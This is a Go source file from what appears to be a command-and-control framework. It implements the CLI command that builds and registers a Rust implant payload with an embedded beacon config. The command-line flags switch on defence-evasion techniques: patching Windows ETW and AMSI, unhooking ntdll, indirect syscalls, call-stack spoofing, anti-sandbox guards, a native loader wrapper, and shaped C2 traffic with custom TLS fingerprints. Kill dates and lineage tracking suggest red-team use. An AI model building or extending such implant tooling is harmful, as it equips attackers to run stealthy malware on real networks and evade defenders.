package main

import (
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"net/url"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"time"

	"github.com/spf13/cobra"
	"google.golang.org/protobuf/types/known/timestamppb"

	pb "github.com/cyberstrike/cyberstrike/gen/go/cyberstrike/v1"
	"github.com/cyberstrike/cyberstrike/internal/ghostbuild"
	"github.com/cyberstrike/cyberstrike/internal/id"
	"github.com/cyberstrike/cyberstrike/internal/noisechan"
	"github.com/cyberstrike/cyberstrike/internal/provision"
	"github.com/cyberstrike/cyberstrike/internal/rustbuild"
	"github.com/cyberstrike/cyberstrike/internal/shaping"
)

var buildFlags struct {
	listener, name, out, serverURL, source, goos, goarch, killDate string
	sleep, jitter, maxConcurrent                                   uint32
	checkinDelay                                                   uint32
	dripDelayMs                                                    uint32
	envGuard                                                       string
	indirectSyscall                                                bool
	telemetryEvasion                                               bool
	apiUnhook                                                      bool
	callStackSpoof                                                 bool
	textSelfEncrypt                                                bool
	rekeyAfterSec                                                  uint32
	rekeyAfterBytes                                                uint64
	ghost                                                          bool
	ghostNative                                                    bool
	ghostBindEnv                                                   string
	ghostCC                                                        string
	proxy                                                          string
	tlsFingerprint                                                 string
	edgeURLs                                                       []string
	edgeTransport                                                  string
	beaconShaping                                                  bool
	implantLang                                                    string
	rustCargo                                                      string
	rustTarget                                                     string
}

var buildCmd = &cobra.Command{
	Use:   "build",
	Short: "Build an embedded-config Workhorse payload and register its lineage",
	RunE: func(cmd *cobra.Command, args []string) error {
		if buildFlags.listener == "" {
			return errors.New("--listener is required")
		}
		implantLang := strings.ToLower(strings.TrimSpace(buildFlags.implantLang))
		if implantLang == "" {
			implantLang = strings.ToLower(strings.TrimSpace(os.Getenv("CYBERSTRIKE_IMPLANT_LANG")))
		}
		if implantLang == "" {
			implantLang = "rust"
		}
		if implantLang == "go" {
			return errors.New("--implant-lang go 已移除：Go 构建路径已删除，当前仅支持 rust")
		}
		if implantLang != "rust" {
			return fmt.Errorf("invalid --implant-lang %q (only rust is supported)", implantLang)
		}
		envGuard, err := provision.NormalizeEnvGuard(buildFlags.envGuard)
		if err != nil {
			return err
		}
		var ghostBindName, ghostBindValue string
		if raw := strings.TrimSpace(buildFlags.ghostBindEnv); raw != "" {
			if !buildFlags.ghostNative {
				return errors.New("--ghost-bind-env requires --ghost-native")
			}
			parts := strings.SplitN(raw, "=", 2)
			if len(parts) != 2 || strings.TrimSpace(parts[0]) == "" || parts[1] == "" {
				return errors.New("--ghost-bind-env must be NAME=VALUE with non-empty name and value")
			}
			ghostBindName, ghostBindValue = strings.TrimSpace(parts[0]), parts[1]
		}
		client, conn, creds, err := connect()
		if err != nil {
			return err
		}
		defer conn.Close()

		setupCtx, cancel := context.WithTimeout(authenticatedContext(context.Background(), creds), 30*time.Second)
		info, err := client.GetServerInfo(setupCtx, &pb.GetServerInfoRequest{})
		if err != nil {
			cancel()
			return err
		}
		listeners, err := client.ListListeners(setupCtx, &pb.ListListenersRequest{})
		if err != nil {
			cancel()
			return err
		}
		var serverURL string
		for _, l := range listeners.GetListeners() {
			if l.GetListenerId() == buildFlags.listener {
				serverURL = l.GetUrl()
				break
			}
		}
		if serverURL == "" {
			cancel()
			return fmt.Errorf("listener %q not found", buildFlags.listener)
		}
		if buildFlags.serverURL != "" {
			serverURL = buildFlags.serverURL
		}
		key, err := noisechan.GenerateStatic()
		if err != nil {
			cancel()
			return err
		}
		implantUUID := id.New()
		keyID := id.Random(12)
		name := buildFlags.name
		if name == "" {
			name = filepath.Base(buildFlags.out)
		}
		if _, err := client.EnrollImplant(setupCtx, &pb.EnrollImplantRequest{
			ImplantUuid: implantUUID, KeyId: keyID, StaticPublicKey: key.Public,
			ListenerId: buildFlags.listener, Name: name, ProfileJson: "{}",
		}); err != nil {
			cancel()
			return err
		}
		if buildFlags.beaconShaping && len(buildFlags.edgeURLs) > 0 {
			cancel()
			return errors.New("--beacon-shaping and --edge-url are mutually exclusive")
		}
		var edgeConfig *provision.EdgeClientConfig
		var beaconConfig *provision.BeaconShapingConfig
		var endpoints []provision.EndpointConfig
		if len(buildFlags.edgeURLs) > 0 || buildFlags.beaconShaping {
			bundle, bundleErr := client.GetEdgeBundle(setupCtx, &pb.GetEdgeBundleRequest{ListenerId: buildFlags.listener})
			if bundleErr != nil {
				cancel()
				return fmt.Errorf("get edge bundle: %w", bundleErr)
			}
			if len(bundle.GetListenerGateKey()) != 32 {
				cancel()
				return errors.New("listener has no edge gate key")
			}
			var profiles []provision.EdgeProfileConfig
			for _, p := range bundle.GetProfiles() {
				spec, parseErr := shaping.Parse([]byte(p.GetSpecJson()))
				if parseErr != nil {
					cancel()
					return fmt.Errorf("profile %s@%d invalid: %w", p.GetProfileId(), p.GetVersion(), parseErr)
				}
				profiles = append(profiles, provision.EdgeProfileConfig{Version: p.GetVersion(), Spec: spec})
			}
			if len(profiles) == 0 {
				cancel()
				return errors.New("no active shaping profile for listener; publish one first")
			}
			if buildFlags.beaconShaping {
				beaconConfig = &provision.BeaconShapingConfig{
					GateKey: base64.StdEncoding.EncodeToString(bundle.GetListenerGateKey()),
					Version: profiles[0].Version, Spec: profiles[0].Spec,
				}
			} else {
				edgeTransport := "edge"
				switch strings.ToLower(strings.TrimSpace(buildFlags.edgeTransport)) {
				case "", "http", "edge":
				case "ws", "wss", "edge-ws":
					edgeTransport = "edge-ws"
				default:
					cancel()
					return fmt.Errorf("invalid --edge-transport %q (want http or ws)", buildFlags.edgeTransport)
				}
				for i, raw := range buildFlags.edgeURLs {
					u, parseErr := url.Parse(strings.TrimSpace(raw))
					if parseErr != nil || u.Host == "" || (u.Scheme != "http" && u.Scheme != "https") {
						cancel()
						return fmt.Errorf("invalid --edge-url %q", raw)
					}
					endpoints = append(endpoints, provision.EndpointConfig{
						URL: strings.TrimRight(strings.TrimSpace(raw), "/"), Transport: edgeTransport, Priority: uint32(i),
					})
				}
				edgeConfig = &provision.EdgeClientConfig{
					GateKey:  base64.StdEncoding.EncodeToString(bundle.GetListenerGateKey()),
					Profiles: profiles,
				}
				serverURL = endpoints[0].URL
			}
		}
		cancel()

		killDate := time.Now().UTC().Add(7 * 24 * time.Hour)
		if buildFlags.killDate != "" {
			killDate, err = time.Parse(time.RFC3339, buildFlags.killDate)
			if err != nil {
				return fmt.Errorf("--kill-date must be RFC3339: %w", err)
			}
			killDate = killDate.UTC()
		}
		if !killDate.After(time.Now()) {
			return errors.New("--kill-date must be in the future")
		}

		var tlsFP *provision.TLSFingerprintConfig
		if strings.TrimSpace(buildFlags.tlsFingerprint) != "" {
			rawFP, readErr := os.ReadFile(buildFlags.tlsFingerprint)
			if readErr != nil {
				return fmt.Errorf("read --tls-fingerprint: %w", readErr)
			}
			tlsFP, err = provision.ParseTLSFingerprint(rawFP)
			if err != nil {
				return err
			}
		}
		cfg := provision.ImplantConfig{
			ListenerID: buildFlags.listener, ServerURL: strings.TrimRight(serverURL, "/"),
			ImplantUUID: implantUUID, KeyID: keyID,
			PrivateKey:        base64.StdEncoding.EncodeToString(key.Private),
			ServerPublicKey:   base64.StdEncoding.EncodeToString(info.GetServerPublicKey()),
			ServerKeyEpoch:    info.GetServerKeyEpoch(),
			ColdRootPublicKey: base64.StdEncoding.EncodeToString(info.GetColdRootPublicKey()),
			SleepSec:          buildFlags.sleep, JitterPct: buildFlags.jitter,
			CheckinDelaySec:    buildFlags.checkinDelay,
			DripDelayMs:        buildFlags.dripDelayMs,
			EnvGuard:           envGuard,
			IndirectSyscall:    buildFlags.indirectSyscall,
			TelemetryEvasion:   buildFlags.telemetryEvasion,
			ApiUnhook:          buildFlags.apiUnhook,
			CallStackSpoof:     buildFlags.callStackSpoof,
			TextSelfEncrypt:    buildFlags.textSelfEncrypt,
			KillDateUnix:       killDate.Unix(),
			MaxConcurrentTasks: buildFlags.maxConcurrent,
			RekeyAfterSec:      buildFlags.rekeyAfterSec,
			RekeyAfterBytes:    buildFlags.rekeyAfterBytes,
			Endpoints:          endpoints, Edge: edgeConfig, Beacon: beaconConfig,
			ProxyURL:       strings.TrimSpace(buildFlags.proxy),
			TLSFingerprint: tlsFP,
		}
		cfgBytes, err := provision.MarshalConfig(cfg)
		if err != nil {
			return err
		}
		if cfg, err = provision.ParseConfig(cfgBytes); err != nil {
			return err
		}
		if cfgBytes, err = provision.MarshalConfig(cfg); err != nil {
			return err
		}
		embedded := base64.StdEncoding.EncodeToString(cfgBytes)

		goos, goarch := buildFlags.goos, buildFlags.goarch
		if goos == "" {
			goos = runtime.GOOS
		}
		if goarch == "" {
			goarch = runtime.GOARCH
		}
		source := buildFlags.source
		if source == "" {
			source = "."
		}
		sourceAbs, err := filepath.Abs(source)
		if err != nil {
			return err
		}
		ghostProfile := buildFlags.ghost || buildFlags.ghostNative
		if buildFlags.ghostNative {
			if (!strings.EqualFold(goos, "windows") && !strings.EqualFold(goos, "linux")) || !strings.EqualFold(goarch, "amd64") {
				return errors.New("--ghost-native requires --goos windows|linux --goarch amd64")
			}
		}
		outAbs, err := filepath.Abs(buildFlags.out)
		if err != nil {
			return err
		}
		if err := os.MkdirAll(filepath.Dir(outAbs), 0o700); err != nil {
			return err
		}

		if err := rustbuild.ValidateTarget(strings.ToLower(goos), strings.ToLower(goarch), buildFlags.ghost, buildFlags.ghostNative, buildFlags.rustTarget); err != nil {
			return err
		}
		buildOutPath := outAbs
		if buildFlags.ghostNative {
			ghostTempDir, err := os.MkdirTemp("", "cs-ghost-native-*")
			if err != nil {
				return err
			}
			defer os.RemoveAll(ghostTempDir)
			coreName := "ghost-core"
			if strings.EqualFold(goos, "windows") {
				coreName = "ghost-core.exe"
			} else {
				coreName = "ghost-core.so"
			}
			buildOutPath = filepath.Join(ghostTempDir, coreName)
		}
		if _, err := rustbuild.Build(cmd.Context(), rustbuild.Options{
			SourceRoot: source, OutPath: buildOutPath, EmbeddedConfigB64: embedded,
			CargoBinary: buildFlags.rustCargo, Target: buildFlags.rustTarget, Ghost: ghostProfile,
			Library: buildFlags.ghostNative && strings.EqualFold(goos, "linux"),
		}); err != nil {
			return err
		}
		if buildFlags.ghostNative {
			wrapCtx, cancelWrap := context.WithTimeout(context.Background(), 2*time.Minute)
			wrapOpts := ghostbuild.Options{
				CorePath: buildOutPath, OutputPath: outAbs, SourceRoot: sourceAbs,
				Compiler: buildFlags.ghostCC, EnvBindName: ghostBindName, EnvBindValue: ghostBindValue,
				DripDelayMs: buildFlags.dripDelayMs,
			}
			var wrapRes *ghostbuild.Result
			var wrapErr error
			if strings.EqualFold(goos, "linux") {
				wrapRes, wrapErr = ghostbuild.BuildLinux(wrapCtx, wrapOpts)
			} else {
				wrapRes, wrapErr = ghostbuild.Build(wrapCtx, wrapOpts)
			}
			cancelWrap()
			if wrapErr != nil {
				return fmt.Errorf("native Ghost wrap failed: %w", wrapErr)
			}
			_ = wrapRes
		}
		binary, err := os.ReadFile(outAbs)
		if err != nil {
			return err
		}
		sum := sha256.Sum256(binary)
		shaHex := hex.EncodeToString(sum[:])
		sizeBytes := int64(len(binary))

		specJSON, _ := json.Marshal(map[string]any{
			"implant_lang": implantLang, "rust_target": buildFlags.rustTarget,
			"goos": goos, "goarch": goarch, "ghost": ghostProfile,
			"ghost_native": buildFlags.ghostNative, "ghost_env_bind": ghostBindName,
			"sleep_sec": buildFlags.sleep, "jitter_pct": buildFlags.jitter,
			"checkin_delay_sec": cfg.CheckinDelaySec, "drip_delay_ms": cfg.DripDelayMs,
			"env_guard": cfg.EnvGuardMode(), "indirect_syscall": cfg.IndirectSyscall, "telemetry_evasion": cfg.TelemetryEvasion, "api_unhook": cfg.ApiUnhook, "call_stack_spoof": cfg.CallStackSpoof, "text_self_encrypt": cfg.TextSelfEncrypt,
			"rekey_after_sec": cfg.EffectiveRekeyAfterSec(), "rekey_after_bytes": cfg.EffectiveRekeyAfterBytes(),
			"kill_date_unix": killDate.Unix(), "source": source,
			"edge": len(endpoints) > 0, "edge_endpoints": len(endpoints), "beacon_shaping": beaconConfig != nil,
			"proxy": cfg.ProxyURL != "", "tls_fingerprint": cfg.TLSFingerprint != nil,
		})
		recordCtx, cancel := context.WithTimeout(authenticatedContext(context.Background(), creds), 30*time.Second)
		defer cancel()
		recorded, err := client.RecordPayload(recordCtx, &pb.RecordPayloadRequest{
			ImplantUuid: implantUUID, ListenerId: buildFlags.listener, Name: name,
			Sha256: shaHex, BuildSpecJson: string(specJSON), KillDate: timestamppb.New(killDate),
			Origin: "cli-build", SizeBytes: sizeBytes,
		})
		if err != nil {
			return err
		}
		fmt.Printf("payload %s built (version %d)\n  implant:  %s\n  file:     %s\n  size:     %d\n  sha256:   %s\n  kill_date: %s\n",
			recorded.GetPayload().GetPayloadId(), recorded.GetPayload().GetVersion(), implantUUID, outAbs, sizeBytes, shaHex, killDate.Format(time.RFC3339))
		return nil
	},
}

var payloadsCmd = &cobra.Command{
	Use:   "payloads",
	Short: "List registered payload lineage",
	RunE: func(cmd *cobra.Command, args []string) error {
		client, conn, creds, err := connect()
		if err != nil {
			return err
		}
		defer conn.Close()
		ctx, cancel := context.WithTimeout(authenticatedContext(context.Background(), creds), 15*time.Second)
		defer cancel()
		resp, err := client.ListPayloads(ctx, &pb.ListPayloadsRequest{})
		if err != nil {
			return err
		}
		fmt.Fprintln(os.Stdout, "PAYLOAD\tVERSION\tPARENT\tORIGIN\tSIZE\tLISTENER\tIMPLANT\tNAME\tSHA256\tKILL_DATE\tCREATED")
		for _, p := range resp.GetPayloads() {
			fmt.Printf("%s\t%d\t%s\t%s\t%d\t%s\t%s\t%s\t%s\t%s\t%s\n", p.GetPayloadId(), p.GetVersion(),
				p.GetParentPayloadId(), p.GetOrigin(), p.GetSizeBytes(), p.GetListenerId(), p.GetImplantUuid(),
				p.GetName(), p.GetSha256(), formatTime(p.GetKillDate()), formatTime(p.GetCreatedAt()))
		}
		return nil
	},
}

func init() {
	rootCmd.AddCommand(buildCmd, payloadsCmd)
	buildCmd.Flags().StringVar(&buildFlags.listener, "listener", "", "listener id")
	buildCmd.Flags().StringVar(&buildFlags.name, "name", "", "payload name")
	buildCmd.Flags().StringVar(&buildFlags.out, "out", "payload.bin", "output binary path")
	buildCmd.Flags().StringVar(&buildFlags.serverURL, "server-url", "", "override listener URL embedded in config")
	buildCmd.Flags().StringVar(&buildFlags.proxy, "proxy", "", "outbound proxy URL embedded in config (http/https CONNECT or socks5/socks5h; credentials in userinfo are never logged)")
	buildCmd.Flags().StringVar(&buildFlags.tlsFingerprint, "tls-fingerprint", "", "outer-TLS fingerprint JSON file (alpn/min_version/max_version/cipher_suites/curves/server_name/disable_session_tickets/disable_http2)")
	buildCmd.Flags().StringVar(&buildFlags.source, "source", ".", "repository root containing implant/workhorse-rs")
	buildCmd.Flags().StringVar(&buildFlags.goos, "goos", "", "target GOOS (default host)")
	buildCmd.Flags().StringVar(&buildFlags.goarch, "goarch", "", "target GOARCH (default host)")
	buildCmd.Flags().StringVar(&buildFlags.killDate, "kill-date", "", "absolute RFC3339 death date (default now+7d)")
	buildCmd.Flags().Uint32Var(&buildFlags.sleep, "sleep", 1, "sleep seconds")
	buildCmd.Flags().Uint32Var(&buildFlags.jitter, "jitter", 10, "jitter percent")
	buildCmd.Flags().Uint32Var(&buildFlags.checkinDelay, "checkin-delay-sec", 0, "quiet seconds between process start and first network handshake (0 = disabled, max 3600)")
	buildCmd.Flags().Uint32Var(&buildFlags.dripDelayMs, "drip-delay-ms", 0, "Drip Loading delay in ms between 64 KiB write chunks (0 = disabled, max 1000)")
	buildCmd.Flags().StringVar(&buildFlags.envGuard, "env-guard", "off", "startup anti-analysis guard: off|debugger|sandbox|strict (default off; self-test skips guard)")
	buildCmd.Flags().BoolVar(&buildFlags.indirectSyscall, "indirect-syscall", false, "route Windows/amd64 BOF/BOF-PE loader memory operations through ntdll indirect syscall stubs")
	buildCmd.Flags().BoolVar(&buildFlags.telemetryEvasion, "telemetry-evasion", false, "patch Windows/amd64 user-mode ETW exports and already-loaded AMSI exports at startup")
	buildCmd.Flags().BoolVar(&buildFlags.apiUnhook, "api-unhook", false, "restore modified ntdll export entry bytes from the clean on-disk ntdll.dll at startup (Windows/amd64)")
	buildCmd.Flags().BoolVar(&buildFlags.callStackSpoof, "call-stack-spoof", false, "push ntdll return-address frames in Windows/amd64 indirect syscall stubs (requires --indirect-syscall)")
	buildCmd.Flags().BoolVar(&buildFlags.textSelfEncrypt, "text-self-encrypt", false, "encrypt Linux Ghost shared-core executable segments during deep idle sleep (requires --ghost-native --goos linux; default off)")
	buildCmd.Flags().Uint32Var(&buildFlags.maxConcurrent, "max-concurrent", 0, "maximum concurrent capability executions (0 = implant default 4, max 32)")
	buildCmd.Flags().Uint32Var(&buildFlags.rekeyAfterSec, "rekey-after-sec", 0, "implant-initiated transport rekey age in seconds (0 = default 21600)")
	buildCmd.Flags().Uint64Var(&buildFlags.rekeyAfterBytes, "rekey-after-bytes", 0, "implant-initiated transport rekey byte volume (0 = default 64 MiB)")
	buildCmd.Flags().BoolVar(&buildFlags.ghost, "ghost", false, "build the Ghost profile (no pivot/P2P engine)")
	buildCmd.Flags().BoolVar(&buildFlags.ghostNative, "ghost-native", false, "wrap the amd64 Ghost core in a native loader (Windows C Stage-0/Stage-1 requires mingw-w64 gcc; Linux same-process ELF loader requires go, gcc/cgo and cargo)")
	buildCmd.Flags().StringVar(&buildFlags.ghostBindEnv, "ghost-bind-env", "", "native Ghost environmental key binding as NAME=VALUE (value is never embedded; Stage-0 reads NAME at runtime)")
	buildCmd.Flags().StringVar(&buildFlags.ghostCC, "ghost-cc", "", "C compiler used for native Ghost Stage-0/Stage-1 (default CYBERSTRIKE_GHOST_CC or x86_64-w64-mingw32-gcc)")
	buildCmd.Flags().StringArrayVar(&buildFlags.edgeURLs, "edge-url", nil, "edge gateway base URL (repeat for primary/backup failover)")
	buildCmd.Flags().StringVar(&buildFlags.edgeTransport, "edge-transport", "http", "edge carrier transport: http (shaped request/response) or ws (shaped RFC6455 /v1/ws action frames)")
	buildCmd.Flags().BoolVar(&buildFlags.beaconShaping, "beacon-shaping", false, "embed the listener's active shaping profile for direct beacon-level HTTP/WS shaping (no edge gateway)")
	buildCmd.Flags().StringVar(&buildFlags.implantLang, "implant-lang", "", "implant implementation to build: rust (only supported; Go build path removed; env CYBERSTRIKE_IMPLANT_LANG)")
	buildCmd.Flags().StringVar(&buildFlags.rustCargo, "rust-cargo", "", "cargo binary for --implant-lang rust (default CYBERSTRIKE_CARGO / CARGO / cargo)")
	buildCmd.Flags().StringVar(&buildFlags.rustTarget, "rust-target", "", "optional Rust target triple (e.g. x86_64-pc-windows-gnu)")
}
